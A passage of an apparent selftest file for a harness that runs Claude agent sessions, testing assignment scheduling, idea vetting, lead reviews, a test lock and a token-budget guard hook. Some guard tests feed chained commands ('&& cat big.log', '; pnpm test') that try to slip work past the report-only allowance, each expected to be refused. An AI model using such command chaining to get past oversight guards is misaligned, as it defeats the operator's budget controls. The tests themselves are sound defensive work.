  const L = await import(join(Q, 'lead.mjs')); const now = Date.parse('2026-11-29T12:00:00Z'); const D = 24 * 3600e3;
  const ms = (id, date, status = 'behind') => ({ id, name: `n${id}`, date, status, projected: null, money: { per: 'once', low: 0, high: 10 }, needs: [{ metric: 'stars', value: 100, actual: 13, state: 'behind' }], work: [{ id: 'T-235', status: 'open', title: 'x' }] });
  const money = { at: now - 3600e3, milestones: [ms('M5', '2027-06-30'), ms('M3', '2027-03-31'), ms('M1', '2026-12-31'), ms('M2', '2027-01-31', 'on-track')] };
  const a = L.moneyWork({ money, items: [], nowMs: now });
  const held = L.moneyWork({ money, items: [{ item: 'money:M1', status: 'taken', at: new Date(now - 20 * D).toISOString() }], nowMs: now });
  const recent = L.moneyWork({ money, items: [{ item: 'money:M1', status: 'dropped', at: new Date(now - 2 * D).toISOString() }], nowMs: now });
  const week = L.moneyWork({ money, items: [{ item: 'money:M1', status: 'done', at: new Date(now - 8 * D).toISOString() }], nowMs: now });
  const full = L.moneyWork({ money, items: [{ item: 'money:M3', status: 'open', at: new Date(now).toISOString() }, { item: 'money:M5', status: 'open', at: new Date(now).toISOString() }], nowMs: now });
  ok('moneyWork: behind milestones become shift assignments earliest due first, at most moneyMax open, one open per milestone, the same milestone again only moneyEveryD days after the last; on-track and a stale snapshot assign nothing',
    a.map((x) => x.item).join() === 'money:M1,money:M3' && /T-235/.test(a[0].brief) && /stars 13 of 100/.test(a[0].brief) && a[0].expect === 'stars above 13' && a[0].check === '2026-12-06'
    && held.map((x) => x.item).join() === 'money:M3' && recent.map((x) => x.item).join() === 'money:M3,money:M5' && week[0].item === 'money:M1'
    && full.length === 0 && L.moneyWork({ money: { ...money, at: now - 30 * 3600e3 }, items: [], nowMs: now }).length === 0 && L.moneyWork({ nowMs: now }).length === 0,
    JSON.stringify([a.map((x) => x.item), held.map((x) => x.item), recent.map((x) => x.item), full]));
}

// ---- money ideas: filed by one session, vetted by another, a pass becomes a build with a kill check (the owner 2026-11-29) ----
{
  const L = await import(join(Q, 'lead.mjs')); const now = Date.parse('2026-11-29T12:00:00Z'); const D = 24 * 3600e3;
  const IS = join(realpathSync(T), 'ideas'); mkdirSync(IS, { recursive: true });
  const idea = (job, ...extra) => spawnSync('node', [join(Q, 'lead.mjs'), 'idea', ...extra], { encoding: 'utf8', env: { ...env, AGENT_TEAM_QUALITY: IS, ARCHESTACK_JOB: job } });
  const full = ['--title', 'paid deploy review', '--buyer', 'https://news.ycombinator.com/item?id=1', '--payout', 'PayPal', '--test', 'a $19 offer on the top deploy page', '--kill', '2 paid orders by 2026-12-20', '--check', 'no free tool does it; the HN poster asked; deploy pain stays'];
  const noBuyer = idea('41', 'add', ...full.slice(0, 2), ...full.slice(4));
  const vague = idea('41', 'add', ...full.slice(0, 2), '--buyer', 'devs', ...full.slice(4));
  const added = idea('41', 'add', ...full);
  const id = (added.stdout.match(/I-\d{8}-\d+/) ?? [''])[0];
  const self = idea('41', 'vet', id, 'pass', '--why', 'looks good');
  const handSelf = idea('', 'add', ...full); const hid = (handSelf.stdout.match(/I-\d{8}-\d+/) ?? [''])[0];
  const handVet = idea('', 'vet', hid, 'pass', '--why', 'x'); const kenVet = idea('', 'vet', hid, 'fail', '--why', 'free in Claude', '--human');
  const other = idea('42', 'vet', id, 'pass', '--why', 'https://example.com/buyer');
  const listed = idea('42', 'list', '--all').stdout;
  ok('idea add/vet: a missing field or a buyer with no URL or quote is refused; the job that filed an idea cannot vet it, a hand session needs --human for a hand-filed one; another job can',
    noBuyer.status === 1 && /--buyer missing/.test(noBuyer.stderr) && vague.status === 1 && /evidence URL/.test(vague.stderr) && /^IDEA I-\d{8}-1$/.test(added.stdout.trim())
    && self.status !== 0 && /author != vetter/.test(self.stderr) && handVet.status !== 0 && /--human/.test(handVet.stderr) && kenVet.status === 0 && other.status === 0
    && new RegExp(`${id} \\[passed\\]`).test(listed) && new RegExp(`${hid} \\[failed\\]`).test(listed),
    JSON.stringify([noBuyer.stderr, vague.stderr, added.stdout, self.stderr, handVet.stderr, kenVet.stderr, other.stderr, listed]));

  const rec = (n, extra = {}) => ({ op: 'add', id: `I-20261129-${n}`, at: new Date(now - (10 - n) * 3600e3).toISOString(), title: `t${n}`, buyer: 'https://x', payout: 'Wise', test: 'offer', kill: '3 orders by 2026-12-10', check: 'a; b; c', author: '7', ...extra });
  const three = [rec(1), rec(2), rec(3)];
  const w0 = L.ideaWork({ ideas: L.foldIdeas(three), items: [], nowMs: now });
  const vetItems = w0.assign.map((x, i) => ({ id: `A-${i}`, item: x.item, status: 'open', at: new Date(now).toISOString() }));
  const w1 = L.ideaWork({ ideas: L.foldIdeas(three, vetItems), items: vetItems, nowMs: now });
  const oldVet = vetItems.map((x) => ({ ...x, status: 'dropped', at: new Date(now - 8 * D).toISOString() }));
  const w2 = L.ideaWork({ ideas: L.foldIdeas(three, oldVet), items: oldVet, nowMs: now });
  ok('ideaWork vet: a proposed idea becomes one idea-vet assignment telling the session it did not write it, oldest first, at most ideaVetWeek in 7 days; an open vet is not repeated (status vetting)',
    w0.assign.map((x) => x.item).join() === 'idea-vet:I-20261129-1,idea-vet:I-20261129-2' && /did NOT write it \(author: 7\)/.test(w0.assign[0].brief) && /idea vet I-20261129-1 pass\|fail/.test(w0.assign[0].brief)
    && w1.assign.length === 0 && L.foldIdeas(three, vetItems)[0].status === 'vetting' && w2.assign.length === 2,
    JSON.stringify([w0.assign.map((x) => x.item), w1.assign, w2.assign.map((x) => x.item)]));

  const passed = [rec(1), rec(2), { op: 'vet', id: 'I-20261129-1', verdict: 'pass', why: 'buyer found', vetter: '8' }, { op: 'vet', id: 'I-20261129-2', verdict: 'pass', why: 'ok', vetter: '8' }];
  const vetDone = [{ id: 'A-0', item: 'idea-vet:I-20261129-1', status: 'done', at: new Date(now - 8 * D).toISOString() }, { id: 'A-1', item: 'idea-vet:I-20261129-2', status: 'done', at: new Date(now - 8 * D).toISOString() }];
  const b0 = L.ideaWork({ ideas: L.foldIdeas(passed, vetDone), items: vetDone, nowMs: now });
  const withBuild = [...vetDone, { id: 'A-2', item: 'idea-build:I-20261129-1', status: 'taken', at: new Date(now).toISOString(), check: '2026-12-10' }];
  const b1 = L.ideaWork({ ideas: L.foldIdeas(passed, withBuild), items: withBuild, nowMs: now });
  ok('ideaWork build: a passed idea becomes one idea-build assignment with expect = its kill number and check = its kill date; at most one build open at once',
    b0.assign.length === 1 && b0.assign[0].item === 'idea-build:I-20261129-1' && b0.assign[0].expect === '3 orders by 2026-12-10' && b0.assign[0].check === '2026-12-10'
    && b1.assign.length === 0 && L.foldIdeas(passed, withBuild)[0].status === 'building' && L.foldIdeas(passed, withBuild)[0].assignment === 'A-2',
    JSON.stringify([b0.assign, b1.assign]));

  const after = (status, verdict, days) => { const items = [{ id: 'A-2', item: 'idea-build:I-20261129-1', status, at: new Date(now - 20 * D).toISOString(), check: '2026-12-10', ...(verdict ? { verdict, verdictWhy: '0 orders' } : {}) }]; return L.ideaWork({ ideas: L.foldIdeas(passed.slice(0, 3), items), items, nowMs: Date.parse('2026-12-10T12:00:00Z') + days * D }).kill; };
  ok('ideaWork kill: a build whose check date passed with a failed verdict, or no verdict 3 days after it, kills the idea; a worked verdict or a check not yet due does not',
    after('done', 'failed', 1).map((x) => x.id).join() === 'I-20261129-1' && /verdict failed/.test(after('done', 'failed', 1)[0].why) && after('done', null, 2).length === 0 && after('dropped', null, 4).length === 1
    && after('done', 'worked', 9).length === 0 && after('done', 'failed', 0).length === 0,
    JSON.stringify([after('done', 'failed', 1), after('done', null, 2), after('dropped', null, 4)]));
}

// ---- the guard enforces the token budget (the owner 2026-11-29: 8 shifts in 6 h ran 1.2-1.5M priced against 300k) ----
{
  const metered = (marker, k, tool, input) => {
    const tp = join(T, `b-${Math.random()}.jsonl`);
    // k thousand priced: 0.1 x cache reads, in two messages (one repeated line: a message is written once per content block)
    const msg = (id) => JSON.stringify({ type: 'assistant', timestamp: '2026-11-29T10:00:00Z', message: { id, model: 'claude-opus', usage: { input_tokens: 0, cache_creation_input_tokens: 0, cache_read_input_tokens: k * 5e3, output_tokens: 0 } } });
    writeFileSync(tp, [JSON.stringify({ type: 'user', message: { content: marker } }), msg('m1'), msg('m1'), msg('m2')].join('\n') + '\n');
    return spawnSync('node', [join(Q, 'guard.mjs')], { input: JSON.stringify({ session_id: `st-${Math.random()}`, transcript_path: tp, tool_name: tool, tool_input: input }), encoding: 'utf8', env: { ...env, ARCHESTACK_HQ: '/r/hq', ARCHESTACK_STUDIO: '/r/studio' } });
  };
  const W = '/r/hq/.claude/worktrees/shift-1';
  const st = (k, tool, input, marker = SHIFT) => metered(marker, k, tool, input).status;
  const over = metered(SHIFT, 320, 'Bash', { command: `cd ${W} && pnpm test` });
  const L = await import(join(Q, 'lead.mjs'));
  const src = readFileSync(join(Q, 'guard.mjs'), 'utf8');
  // 2026-11-30: a report's text holds ; && || inside its quotes; the old split cut it there and refused every real report past the budget
  const rep = 'bash scripts/agent-team-gate.sh report lead R-1 "found: box offline; did: skipped && parked || none · Advanced: none, needs the owner" https://x/1';
  // 2026-11-30: the guard let work run to 1.5 x, so cost:shift (over the budget) never cleared; wrap-up now from 0.85 x, report-only past 1.1 x
  const now = new Date().toISOString();
  ok('guard token budget: wrap-up starts at 0.85 x (a shift at 270k cannot run tests, can push), past 1.1 x only the report (a push at 340k is refused); costOver counts a session only past 1.15 x',
    st(270, 'Bash', { command: `cd ${W} && pnpm test` }) === 2 && st(270, 'Bash', { command: `git-archestack -C ${W} push -q` }) === 0
    && st(340, 'Bash', { command: `git-archestack -C ${W} push -q` }) === 2 && st(340, 'Bash', { command: 'bash scripts/agent-team-gate.sh report shift T-1 did' }) === 0
    && L.costOver([{ who: 'shift', routine: 'shift', run_id: 'shift@c', at: now, tokens: { in: 330e3, cached: 0, out: 0 } }]).length === 0
    && L.costOver([{ who: 'shift', routine: 'shift', run_id: 'shift@d', at: now, tokens: { in: 360e3, cached: 0, out: 0 } }]).length === 1, '');

  // 2026-12-03: 4 of 8 unreported runs (job311, job316...) had their report refused: they called the gate by an absolute or worktree-relative path (real commands, job316 transcript)
  const abs = '/Users/your-user/dev/archestack-hq/.claude/worktrees/shift-2/scripts/agent-team-gate.sh report "dev s2" "redo R-20261203-4" "found: drain ran 9 min · did: fixed; PR merged · Advanced: E8" https://x/1';
  const viaCd = 'cd /Users/your-user/dev/archestack-hq; .claude/worktrees/shift-2/scripts/agent-team-gate.sh report "dev s2" "redo R-4" "found: x · did: y"';
  ok('guard token budget: the gate report passes past the budget and past 1.5 x by an absolute path, a worktree-relative path or bash + path; another script, a path with a shell word, or a command chained after it is still refused',
    st(320, 'Bash', { command: abs }) === 0 && st(460, 'Bash', { command: abs }) === 0 && st(460, 'Bash', { command: viaCd }) === 0
    && st(460, 'Bash', { command: 'bash /r/hq/scripts/agent-team-gate.sh report lead R-1 did' }) === 0
    && st(460, 'Bash', { command: '/r/hq/scripts/agent-team-gate.sh deploy' }) === 2 && st(460, 'Bash', { command: '/r/hq/scripts/other-gate.sh report x' }) === 2
    && st(460, 'Bash', { command: 'cat /r/hq/x | /r/hq/scripts/agent-team-gate.sh report x' }) === 2 && st(460, 'Bash', { command: abs + ' && cat big.log' }) === 2, '');

  ok('guard token budget: a real report (quoted text with ; && ||) passes past the budget and past 1.5 x; a command chained after the closing quote is still refused',
    st(320, 'Bash', { command: rep }) === 0 && st(460, 'Bash', { command: rep }) === 0 && st(460, 'Bash', { command: `${rep} && cat big.log` }) === 2
    && st(460, 'Bash', { command: `${rep}; pnpm test` }) === 2 && st(460, 'Bash', { command: "bash scripts/agent-team-gate.sh report lead R-1 'it; \"x' ; pnpm test" }) === 2
    && st(320, 'Bash', { command: `${rep}\ncat big.log` }) === 2, '');

  ok('guard token budget: under the budget a shift works as before; past it only wrap-up passes (gate, git-archestack, gh-archestack, closing the item, TASKS.md) and the refusal names the meter; past 1.5 x only the gate report and assign done|drop; a duplicated message counts once; a normal session is never metered; the numbers match lead.mjs TOKEN_BUDGET',
    st(250, 'Bash', { command: `cd ${W} && pnpm test` }) === 0
    && over.status === 2 && /token budget spent: 320k of 300k/.test(over.stderr)
    && st(320, 'Bash', { command: `git-archestack -C ${W} push -q` }) === 0 && st(320, 'Bash', { command: 'bash scripts/agent-team-gate.sh report shift T-1 did' }) === 0
    && st(320, 'Bash', { command: 'node scripts/quality/lead.mjs assign drop A-1 --why x' }) === 0 && st(320, 'Write', { file_path: `${W}/TASKS.md` }) === 0
    && st(320, 'Write', { file_path: `${W}/src/x.ts` }) === 2 && st(320, 'Agent', { prompt: 'x' }) === 2 && st(320, 'Bash', { command: `git-archestack -C ${W} status && cat big.log` }) === 2
    && st(460, 'Bash', { command: `git-archestack -C ${W} push -q` }) === 2 && st(460, 'Bash', { command: 'bash scripts/agent-team-gate.sh report shift T-1 did' }) === 0 && st(460, 'Write', { file_path: `${W}/TASKS.md` }) === 2
    && st(5000, 'Bash', { command: 'cat x' }, 'hello') === 0
    && JSON.stringify(Object.fromEntries(Object.entries(L.TOKEN_BUDGET).sort())) === JSON.stringify(Object.fromEntries(Object.entries(eval(`(${/const BUDGET = (\{[^}]+\})/.exec(src)[1]})`)).sort())),
    over.stderr.slice(0, 200));
}

// ---- the lead's review every 3 h until the team is steady (the owner 2026-11-28) ----
{
  const Ld = await import(join(Q, 'lead.mjs'));
  const now = Date.parse('2026-11-28T12:00:00Z'); const at = (h) => new Date(now - h * 36e5).toISOString();
  const run = (h, noop, who = 'dev s1') => ({ at: at(h), run_id: `shift@${h}`, routine: 'shift', who, item: 'x', did: noop ? 'Advanced: none, waits' : 'merged it · Advanced: E10', links: noop ? [] : ['https://github.com/your-org/ops/pull/1'], result: noop ? 'no-change' : 'done', tokens: { in: 1000, cached: 0, out: 0 } });
  const good = [...Array.from({ length: 8 }, (_, i) => run(1 + i * 2.5, false)), ...Array.from({ length: 8 }, (_, i) => run(25 + i * 2.5, false))];
  const bad = [...good, run(0.5, true), run(0.6, true), run(0.7, true)];
  const thin = good.slice(0, 8);
  const sOk = Ld.steady(good, [], now); const sBad = Ld.steady(bad, [], now); const sThin = Ld.steady(thin, [], now); const sSig = Ld.steady(good, [{ kind: 'PR', key: 'pr:#1' }], now); const sRedo = Ld.steady(good, [{ kind: 'REDO', key: 'redo:R-1' }], now);
  ok('lead steady: two days in a row at or under 5% no-ops with at least 6 runs each and no streak, blocker or green-PR signal; a bad day, a day with too few runs or such a signal is not steady; the reason gives the shares',
    sOk.ok && !sBad.ok && !sThin.ok && !sSig.ok && sRedo.ok && /no-op share 27% of 11, then 0% of 8/.test(sBad.why), JSON.stringify([sOk, sBad, sThin]));
  const seen = { hash: Ld.signalHash([]), keys: [], at: now - 181 * 6e4 };
  const r1 = Ld.leadTrigger({ signals: [], last: seen, runsSince: 2, nowMs: now, tight: true });
  const r2 = Ld.leadTrigger({ signals: [], last: seen, runsSince: 0, nowMs: now, tight: true });
  const r3 = Ld.leadTrigger({ signals: [], last: { ...seen, at: now - 60 * 6e4 }, runsSince: 5, nowMs: now, tight: true });
  const r4 = Ld.leadTrigger({ signals: [], last: seen, runsSince: 5, nowMs: now });
  const sg = [{ kind: 'NOOP', key: 'noop' }]; const seenSg = { hash: Ld.signalHash(sg), keys: ['noop'], at: now - 181 * 6e4 };
  const r5 = Ld.leadTrigger({ signals: sg, last: seenSg, runsSince: 1, nowMs: now, tight: true }); const r6 = Ld.leadTrigger({ signals: sg, last: seenSg, runsSince: 1, nowMs: now });
  ok('lead trigger: while the team is not steady a review is owed every 3 h for any window in which a run finished, with or without a stuck signal; never with no run, never inside 3 h, and not at all once steady (then only a changed picture or 8 runs)',
    r1.fire && /^review of the last 3 h \(2 runs, 0 signal/.test(r1.why) && !r2.fire && !r3.fire && !r4.fire && r5.fire && /^review/.test(r5.why) && !r6.fire, JSON.stringify([r1, r2, r3, r4, r5, r6]));
  const rv = Ld.reviewText([...bad, { at: at(0.2), run_id: 'lead@x', routine: 'lead', who: 'lead', item: 'merged the idle PRs', did: 'did: merged', links: ['https://github.com/your-org/ops/pull/9'] }], [], now).join('\n');
  ok('lead review: the brief compares the last 3 h with the 3 h before, says why the team is or is not steady, lists the runs of the window with outcome and cost and the lead\'s own last changes to check',
    /^## Review of the last 3 h \(not steady: reviewed every 3 h\)\nOutcome 3 h: 5 runs, 2 moved, 3 no-op \(60%\)/.test(rv) && /\nbefore that: Outcome 3 h: 1 runs, 1 moved, 0 no-op/.test(rv) && /- shift@0\.5 · dev s1 · x · noop · 1k/.test(rv) && /Your last changes[^\n]*\n- lead@x · merged the idle PRs · https:\/\/github\.com\/your-org\/ops\/pull\/9/.test(rv) && !/- lead@x · lead/.test(rv), rv);
  const gateSrc = readFileSync(join(ROOT, 'scripts/agent-team-gate.sh'), 'utf8'); const coSrc = readFileSync(join(Q, 'coordinator.mjs'), 'utf8');
  const dayRows = [0.5, 1, 1.5].map((h) => ({ ...run(h, true), did: 'tried: T-5; T-6 · Advanced: none' }));
  const sgs = Ld.signals({ runs: dayRows, high: [{ kind: 'WAIT', id: 'T-5' }, { kind: 'HIGH', id: 'T-6' }] }, now).filter((x) => x.kind === 'BLOCKER').map((x) => x.key);
  ok('lead wiring: the coordinator asks steady() and passes tight to the trigger, the lead gate opens a review job with no stuck signal, the playbook says what a review does; a row that only waits for its date is never a blocker signal',
    /tight: !calm\.ok/.test(coSrc) && /review of the last/.test(gateSrc) && /## Review every 3 h/.test(readFileSync(join(ROOT, 'agent-team/lead.md'), 'utf8')) && sgs.join() === 'blocker:T-6', sgs.join());
}

// ---- assignments carry an expected outcome and get the lead's verdict (from FN HQ's decisions ledger, 2026-11-28) ----
{
  const Ld = await import(join(Q, 'lead.mjs'));
  const now = Date.parse('2026-11-28T12:00:00Z'); const t = new Date(now - 36e5).toISOString();
  const items = Ld.foldAssignments([
    { op: 'add', id: 'A-1', to: 'shift', item: 'T-1', brief: 'b', expect: 'package-cta clicks 0 -> 5 a week', check: '2026-12-05', at: t }, { op: 'take', id: 'A-1', slot: '1', at: t }, { op: 'done', id: 'A-1', evidence: 'https://x/1', at: t },
    { op: 'add', id: 'A-2', to: 'shift', item: 'T-2', brief: 'b', expect: 'no green PR idle', at: t }, { op: 'done', id: 'A-2', evidence: 'https://x/2', at: t },
    { op: 'add', id: 'A-3', to: 'shift', item: 'T-3', brief: 'b', at: t }, { op: 'drop', id: 'A-3', why: 'waits on the owner', at: t }, { op: 'verdict', id: 'A-3', verdict: 'failed', why: 'needed a login', at: t },
    { op: 'add', id: 'A-4', to: 'shift', item: 'T-4', brief: 'b', at: t },
  ], now);
  const v = Ld.verdictsDue(items, now); const rv = Ld.reviewText([], [], now, items).join('\n');
  ok('lead assignments: one carries its expected outcome and check date; a done or dropped one waits for the lead\'s verdict (not before its check date), a failed one comes back in the next review, an open one with no expected outcome is named',
    v.due.map((x) => x.id).join() === 'A-2' && v.failed.map((x) => x.id).join() === 'A-3' && v.vague.map((x) => x.id).join() === 'A-4' && Ld.verdictsDue(items, Date.parse('2026-12-06T00:00:00Z')).due.map((x) => x.id).join() === 'A-1,A-2'
    && /your verdict is owed[^\n]*\n- A-2 \[done\] T-2 · expected: no green PR idle · https:\/\/x\/2/.test(rv) && /Failed before[^\n]*\n- A-3 T-3 · needed a login/.test(rv) && /Open with no expected outcome: A-4/.test(rv), rv);
}

// verify-lock (2026-11-28): one heavy check at a time on this Mac. `pnpm test`, `pnpm lint` and `pnpm quality:selftest`
// run through it; the lock path is shared with the another team's wrapper so both teams wait on each other.
cover('verify-lock.mjs');
{
  const lock = join(T, 'verify.lock'); const marks = join(T, 'verify-lock-marks.txt'); writeFileSync(marks, '');
  const venv = { ...process.env, AGENT_TEAM_QUALITY: join(T, 'verify-lock-state'), HQ_VERIFY_LOCK: lock, HQ_VERIFY_LOCK_POLL_MS: '100' };
  delete venv.CI; delete venv.HQ_VERIFY_LOCK_HELD;
  const mark = (id, ms) => ['-e', `const fs=require('fs');fs.appendFileSync(${JSON.stringify(marks)},'s${id}\\n');setTimeout(()=>fs.appendFileSync(${JSON.stringify(marks)},'e${id}\\n'),${ms})`];
  const start = (argv, e = venv) => new Promise((res) => { const c = spawn('node', [join(Q, 'verify-lock.mjs'), ...argv], { env: e }); let err = ''; c.stderr.on('data', (d) => { err += d; }); c.on('close', (code) => res({ code, err })); });
  const [a, b] = await Promise.all([start(['--', 'node', ...mark('A', 600)]), start(['--', 'node', ...mark('B', 600)])]);
  const lines = readFileSync(marks, 'utf8').trim().split('\n').join(',');
  ok('verify-lock: two heavy checks started together run one after the other, the waiting one names the holder, and the lock is gone after',
    a.code === 0 && b.code === 0 && /^(sA,eA,sB,eB|sB,eB,sA,eA)$/.test(lines) && /waiting for the machine test lock \(held by pid \d+/.test(a.err + b.err) && !existsSync(lock), `${lines} ${a.err}${b.err}`);
  mkdirSync(lock); writeFileSync(join(lock, 'owner.json'), JSON.stringify({ pid: process.pid, cwd: T, cmd: 'held by the selftest', at: new Date().toISOString() }));
  const late = await start(['--timeout-min', '0.005', '--', 'node', ...mark('D', 10)]);
  const nested = await start(['--', 'node', ...mark('N', 10)], { ...venv, HQ_VERIFY_LOCK_HELD: '1' });
  ok('verify-lock: no lock in time exits 75 and the command does not run; a command inside a locked one does not wait on itself',
    late.code === 75 && !readFileSync(marks, 'utf8').includes('sD') && nested.code === 0 && readFileSync(marks, 'utf8').includes('eN'), `${late.code} ${late.err} ${nested.code} ${nested.err}`);
  writeFileSync(join(lock, 'owner.json'), JSON.stringify({ pid: 999999, cwd: T, cmd: 'a dead run', at: new Date().toISOString() }));
  const dead = await start(['--', 'node', ...mark('E', 10)]);
  writeFileSync(marks, ''); mkdirSync(lock, { recursive: true }); writeFileSync(join(lock, 'owner.json'), JSON.stringify({ pid: process.pid, cwd: T, cmd: 'a hung run', at: new Date(Date.now() - 61 * 60_000).toISOString() }));
  const old = await start(['--', 'node', ...mark('F', 10)]);
  const pkg = JSON.parse(readFileSync(join(ROOT, 'package.json'), 'utf8')).scripts;
  ok('verify-lock: a lock whose holder is dead or older than 60 min is taken over; pnpm test, lint and quality:selftest go through the lock',
    dead.code === 0 && old.code === 0 && readFileSync(marks, 'utf8').includes('eF') && !existsSync(lock) && ['test', 'lint', 'quality:selftest'].every((k) => pkg[k].startsWith('node scripts/quality/verify-lock.mjs -- ')), `${dead.code} ${dead.err} ${old.code} ${old.err}`);
}

// Repeat alerts (2026-11-28): 45 of 541 hq comments in a week were a watchdog run re-posting an unchanged alert.
// src/core/notify.ts compares with the newest post on the issue, so the check works from any runner with no local state.
{
  const r = spawnSync('node', ['--input-type=module', '-e', `import { isRepeat } from ${JSON.stringify(join(ROOT, 'src/core/notify.ts'))};
    const now = Date.parse('2026-11-28T12:00:00Z'); const last = { body: 'queue: 3 late\\n\\n- a/b', at: '2026-11-28T01:30:00Z' };
    console.log([isRepeat(last, 'queue: 3 late\\n- a/b ', now), isRepeat(last, 'queue: 4 late\\n\\n- a/b', now), isRepeat({ ...last, at: '2026-11-27T11:00:00Z' }, last.body, now), isRepeat(null, last.body, now)].join());`], { encoding: 'utf8', env: { ...process.env, GITHUB_TOKEN: '' } });
  ok('notify: the same alert text as the newest post on the issue inside 24 h is not posted again; a changed text, a reminder after 24 h and a first post go through',
    r.stdout.trim() === 'true,false,false,false', r.stdout + r.stderr);
}

{
  // 2026-11-30: three lead sessions ran out of budget, the guard refused their reports, and each diagnosis died with the session
  const { sessionEnd } = await import(join(Q, 'coordinator.mjs'));
  const L = (o) => JSON.stringify(o);
  const said = (t) => L({ type: 'assistant', message: { content: [{ type: 'text', text: t }] } });
  const res = (out, err = false) => L({ type: 'user', message: { content: [{ type: 'tool_result', tool_use_id: 'x', is_error: err, content: out }] } });
  const silent = sessionEnd([said('Checking the box.'), res('archestack-guard (lead): blocked: token budget spent', true), said('Box offline since 02:07; the fix is on a branch.')].join('\n'));
  const done = sessionEnd([said('Reporting.'), res([{ type: 'text', text: 'run recorded\nlogged (cloud: #964)' }]), said('Done.')].join('\n'));
  const local = sessionEnd([res('logged (cloud: skipped, local only)'), 'not json'].join('\n'));
  const refused = sessionEnd([res('report refused: no smoke scenario'), res('logged (cloud: #1)', true)].join('\n'));
  ok('unreported session: no gate report line among its tool results is unreported, and its last text is what the next run reads; a report logged to the cloud or locally counts, a refused or failed one does not',
    !silent.reported && silent.last === 'Box offline since 02:07; the fix is on a branch.' && done.reported && done.last === 'Done.' && local.reported && !refused.reported && sessionEnd('').last === '',
    JSON.stringify([silent, done, local, refused]));
  const src = readFileSync(join(Q, 'coordinator.mjs'), 'utf8');
  ok('unreported session: the coordinator records a done session with no report before it finishes the job, and marks the job unreported; the lead counts unreported jobs',
    /const silent = !lim && run\?\.status === 'done' && recordUnreported\(j, r\.id\);\s*\n\s*finish\(j\.id, lim \? \{ limitUntil: lim\.until \} : \{ result: silent \? 'unreported'/.test(src)
    && /\(killed\|lost\|unreported\)/.test(readFileSync(join(Q, 'lead.mjs'), 'utf8')), '');
}

{
  // 2026-12-02 (ported from FN hq): every session is a row in hq.db from queue to end, with its task ids and condensed conversation
  cover('sessions.mjs');
  const S = join(T, 'sessions'); const P = join(S, 'projects', '-wt-shift'); mkdirSync(P, { recursive: true });
  const sid = '0a1b2c3d-1111-2222-3333-444455556666';
  const L = (o) => JSON.stringify(o);
  writeFileSync(join(P, `${sid}.jsonl`), [
    L({ type: 'user', message: { content: 'Shift for slot 10:07: work T-412' } }),
    L({ type: 'assistant', message: { content: [{ type: 'text', text: 'Fixing T-412, then R-20261202-1.' }, { type: 'tool_use', name: 'Bash', input: { command: 'pnpm   test' } }] } }),
    L({ type: 'user', message: { content: [{ type: 'tool_result', is_error: true, content: 'exit 1' }] } }),
    L({ type: 'user', isMeta: true, message: { content: 'meta T-999' } }), 'not json'].join('\n'));
  const r = spawnSync('node', ['--input-type=module', '-e', `const q = await import(${JSON.stringify(join(Q, 'queue.mjs'))}); const s = await import(${JSON.stringify(join(Q, 'sessions.mjs'))});
    const a = q.enqueue({ routine: 'shift', reason: 'slot 10:07 + redo R-20261202-1 @site', priority: 1 }, Date.now());
    const queued = s.list({}).map((x) => x.id + ':' + x.status + ':' + x.tasks.join('|'));
    const idle = q.enqueue({ routine: 'scout', reason: 'slot 04:20' }); q.finish(idle, { result: 'idle: IDLE no work' });
    q.begin(a, '${sid}'); const running = s.detail('${sid}');
    q.finish(a, { result: 'done' }); const done = s.detail('0a1b2c3d');
    const b = q.enqueue({ routine: 'shift', reason: 'slot 10:37' }); q.begin(b, 'ffffffff-0000-0000-0000-000000000000'); q.finish(b, { limitUntil: Date.now() + 36e5 });
    const limited = s.list({ limit: 10 }).map((x) => x.id.slice(0, 8) + ':' + x.status);
    console.log(JSON.stringify({ queued, running: running.status, placeholderGone: !s.detail('job-' + a), done: { status: done.status, tasks: done.tasks, kinds: done.messages.map((m) => m.kind), prompt: done.prompt, tool: done.messages.find((m) => m.kind === 'tool')?.text },
      limited, byTask: s.list({ task: 'T-412' }).map((x) => x.id), idleGone: !s.detail('job-' + idle), keys: s.keysIn('T-1 N-045 R-20261202-1 UTF-8 v2-3 T-12345') }));`],
  { encoding: 'utf8', env: { ...process.env, HQ_DB: join(S, 'hq.db'), HQ_TRANSCRIPTS: join(S, 'projects'), AGENT_TEAM_QUALITY: join(S, 'q') } });
  let o = {}; try { o = JSON.parse(r.stdout.trim().split('\n').at(-1)); } catch { o = { error: (r.stdout + r.stderr).slice(-400) }; }
  ok('sessions: a queued job is an in-queue row with the task ids its reason names; a job the gate found idle leaves no row',
    o.queued?.length === 1 && /^job-\d+:in-queue:R-20261202-1$/.test(o.queued[0]) && o.idleGone === true, JSON.stringify(o));
  ok('sessions: the started session replaces the placeholder; at the end its transcript (searched in every project folder) gives the prompt, text, one line per tool call and failed results, and the task ids it named',
    o.running === 'in-process' && o.placeholderGone === true && o.done?.status === 'done' && o.done.prompt === 'Shift for slot 10:07: work T-412'
    && o.done.kinds.join() === 'text,text,tool,error' && o.done.tool === 'Bash · pnpm test' && ['R-20261202-1', 'T-412'].every((k) => o.done.tasks.includes(k)) && !o.done.tasks.includes('T-999')
    && o.byTask?.length === 1, JSON.stringify(o));
  ok('sessions: a usage-limit death keeps its session row as failed and the re-queued job gets a new in-queue placeholder; keysIn takes board, human and redo ids only',
    o.limited?.includes('ffffffff:failed') && o.limited.some((x) => x.startsWith('job-')) && JSON.stringify(o.keys) === JSON.stringify(['T-1', 'N-045', 'R-20261202-1']), JSON.stringify(o));
  const qsrc = readFileSync(join(Q, 'queue.mjs'), 'utf8');
  ok('sessions: queue.mjs mirrors into sessions.mjs only inside try/catch (a sessions failure never blocks a job)', /const mirror = \(f\) => \{ try \{ f\(\); \} catch/.test(qsrc) && !/^\s*sessions\.\w+\(/m.test(qsrc), '');
}

{
  // the model a session ran on (the owner 2026-12-04: shown on the board's Sessions page), from its transcript; an hq.db from before gets the column
  const M = join(realpathSync(T), 'sess-model'); const P = join(M, 'projects/p'); mkdirSync(P, { recursive: true });
  const sid = '0b1c2d3e-0000-0000-0000-000000000000'; const L = (o) => JSON.stringify(o);
  writeFileSync(join(P, `${sid}.jsonl`), [L({ type: 'user', message: { content: 'work T-7' } }),
    ...[1, 2].map(() => L({ type: 'assistant', message: { model: 'claude-opus-5-5', content: [{ type: 'text', text: 'ok' }] } })),
    L({ type: 'assistant', message: { model: 'claude-haiku-5-5', content: [{ type: 'text', text: 'ok' }] } }),
    L({ type: 'assistant', message: { model: '<synthetic>', content: [{ type: 'text', text: 'limit' }] } })].join('\n'));
  const r = spawnSync('node', ['--input-type=module', '-e', `const h = await import(${JSON.stringify(join(Q, 'hqdb.mjs'))});
